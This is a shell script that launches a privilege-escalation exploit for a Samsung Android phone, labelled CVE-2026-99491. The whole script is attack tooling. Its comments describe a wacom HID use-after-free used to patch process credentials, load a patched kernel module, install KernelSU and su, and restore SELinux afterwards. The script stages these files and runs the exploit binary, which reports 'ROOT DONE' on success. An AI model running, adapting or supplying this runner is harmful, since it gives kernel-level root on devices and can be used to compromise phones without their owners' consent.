#!/system/bin/sh
# CVE-2026-99491 S26U (SM-S948U) one-shot runner.
# Runs the exploit binary staged by the app. The binary handles:
#  - wacom HID UAF -> cred/cap patch (CAP_SYS_MODULE)
#  - profile/KMI/manager gating, extracting the selected manager's own
#    KO for this device's KMI from its ksud (bundled ksu_module.bin beside
#    the binary, if present, is only a fallback; export CVE99491_MODULE
#    yourself to force a specific module file)
#  - ko_patch + finit_module(allow_shell=1)
#  - ksud stage/install + su verification + SELinux enforcing restore
set -eu

D=$(cd "$(dirname "$0")" && pwd)
cd "$D"
export TMPDIR="$D"

log() { echo "$*"; }

log "[*] CVE-2026-99491 S26U"
log "[*] uname=$(uname -r)"
log "[*] uid=$(id -u) ctx=$(cat /proc/self/attr/current 2>/dev/null || echo unknown)"

if [ ! -x "$D/s26u_99491" ]; then
  log "FAIL=missing_binary"
  exit 1
fi
if [ ! -f "$D/ko-syms.txt" ]; then
  log "FAIL=missing_ko_syms"
  exit 1
fi
if [ ! -f "$D/ksu_module.bin" ]; then
  # Not fatal: the binary extracts the selected manager's KO from its
  # ksud at run time; ksu_module.bin is only the bundled fallback.
  log "[*] no bundled ksu_module.bin; KO will be extracted from the selected manager"
fi

# Deliberately do not export CVE99491_MODULE: leaving it unset lets the
# binary pick the selected manager's KO dynamically. Export it yourself
# before invoking this script to force a specific module file instead.
export CVE99491_SYMS="$D/ko-syms.txt"
export CVE99491_KSUD_STAGE="$D/ksud"

# Run exploit. It prints ROOT DONE on success.
"$D/s26u_99491" 2>&1
rc=$?
if [ $rc -ne 0 ]; then
  log "FAIL=exploit_rc_$rc"
  exit "$rc"
fi
exit 0
